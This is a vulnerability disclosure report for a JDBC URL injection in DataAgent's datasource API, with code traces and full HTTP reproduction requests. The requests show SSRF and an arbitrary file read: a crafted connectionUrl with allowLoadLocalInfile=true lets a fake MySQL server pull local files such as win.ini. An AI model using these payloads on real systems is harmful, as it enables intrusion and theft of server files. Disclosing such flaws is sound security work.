# DataAgent datasource JDBC URL injection (SSRF + arbitrary file read)

## Vulnerability Introduction

The datasource API of DataAgent accepts a user-supplied `connectionUrl` (JDBC URL) and passes it, unvalidated, verbatim to `DriverManager.getConnection`. An attacker can make the server connect to arbitrary addresses (SSRF), or connect to a fake MySQL server and read arbitrary local files via `LOCAL INFILE`.

**CWE:** CWE-918, CWE-200 · **CVSS 3.1:** 6.8 (`CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:N/A:N`) · **Affected version:** spring-ai-alibaba/DataAgent @ 27e7baa · **Repository:** https://github.com/spring-ai-alibaba/DataAgent

## vulnerability analysis

**Entity field：** `entity/Datasource.java:52` — `connectionUrl` has no validation annotations.

![entity/Datasource.java 52 — connectionUrl without validation](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-231115.png)

**Resolution layer：** `service/datasource/handler/DatasourceTypeHandler.java:47-53` — `resolveConnectionUrl` returns the user-supplied `connectionUrl` first, verbatim.

![DatasourceTypeHandler.java 47-53 — resolveConnectionUrl returns user connectionUrl as-is](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-231145.png)

```java
default String resolveConnectionUrl(Datasource datasource) {
    String existing = datasource.getConnectionUrl();
    if (StringUtils.hasText(existing)) {
        return existing;
    }
    return buildConnectionUrl(datasource);
}
```

**Trigger point：** `service/datasource/impl/DatasourceServiceImpl.java:185-200` — connection test `testConnection` → `realConnectionTest` → `pool.ping(config)` (endpoint `POST /api/datasource/{id}/test`).

![service/datasource/impl/DatasourceServiceImpl.java 161-180 — testConnection](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-231250.png)
![DatasourceServiceImpl.java 185-203 — realConnectionTest → pool.ping(config)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-231258.png)

**Sink：** `connector/pool/AbstractDBConnectionPool.java:69-78` — `ping()` directly calls `DriverManager.getConnection(jdbcUrl, ...)`; `jdbcUrl` is the user-supplied `connectionUrl`.

![connector/pool/AbstractDBConnectionPool.java 69-78 — DriverManager.getConnection(jdbcUrl, ...)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-231339.png)

```java
public ErrorCodeEnum ping(DbConfigBO config) {
    String jdbcUrl = config.getUrl();
    ...
    try (Connection connection = DriverManager.getConnection(jdbcUrl, config.getUsername(), config.getPassword());
```

Since `connectionUrl` is passed through as a full string, an attacker can append arbitrary driver parameters (e.g. `allowLoadLocalInfile=true`).

## Vulnerability reproduction

### data packet (SSRF: make the app connect to an arbitrary address)

```http
POST /api/datasource HTTP/1.1
Host: 127.0.0.1:8065
Content-Type: application/json

{"name":"h1-ssrf-probe","type":"mysql","host":"127.0.0.1","port":9999,"databaseName":"intranet_probe","username":"u","password":"p","connectionUrl":"jdbc:mysql://127.0.0.1:9999/intranet_probe"}
```

Response HTTP 200:

```json
{"id":4,"name":"h1-ssrf-probe","type":"mysql","host":"127.0.0.1","port":9999,"databaseName":"intranet_probe","username":"u","status":"active","testStatus":"unknown","description":null,"creatorId":null,"createTime":null,"updateTime":null}
```

![POST /api/datasource → 200 (id=4)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-230427.png)

```http
POST /api/datasource/4/test HTTP/1.1
Host: 127.0.0.1:8065
```

Response HTTP 200: `{"success":false,"message":"连接测试失败","data":null}`; the attacker's TCP listener on 127.0.0.1:9999 receives a connection from the application server (`TCP connection from 127.0.0.1:xxxxx`).

![POST /api/datasource/4/test → 200 {"success":false,"message":"连接测试失败",...}](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-230434.png)

![Screenshot: attacker TCP listener on 127.0.0.1:9999 receives a connection from the application server (to be added)]

### data packet (arbitrary file read: fake MySQL server + LOCAL INFILE)

```http
POST /api/datasource HTTP/1.1
Host: 127.0.0.1:8065
Content-Type: application/json

{"name":"h1-file-read","type":"mysql","host":"127.0.0.1","port":3307,"databaseName":"steal","username":"u","password":"p","connectionUrl":"jdbc:mysql://127.0.0.1:3307/steal?allowLoadLocalInfile=true&allowPublicKeyRetrieval=true&useSSL=false"}
```

Response HTTP 200:

```json
{"id":6,"name":"h1-file-read","type":"mysql","host":"127.0.0.1","port":3307,"databaseName":"steal","username":"u","status":"active","testStatus":"unknown","description":null,"creatorId":null,"createTime":null,"updateTime":null}
```

![POST /api/datasource → 200 (id=6), connectionUrl carries allowLoadLocalInfile=true](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-230803.png)

```http
POST /api/datasource/6/test HTTP/1.1
Host: 127.0.0.1:8065
```

Response HTTP 200: `{"success":true,"message":"连接测试成功","data":null}`

![POST /api/datasource/6/test → 200 {"success":true,"message":"连接测试成功"}](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-230808.png)

The attacker's fake MySQL server returns a `LOCAL INFILE` request after the handshake (`C:\Windows\win.ini`), and receives the file content sent back by the JDBC client (92 bytes, sha256 identical to the original file).

![fake MySQL server terminal — receives the win.ini content sent back via LOCAL INFILE](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-230815.png)
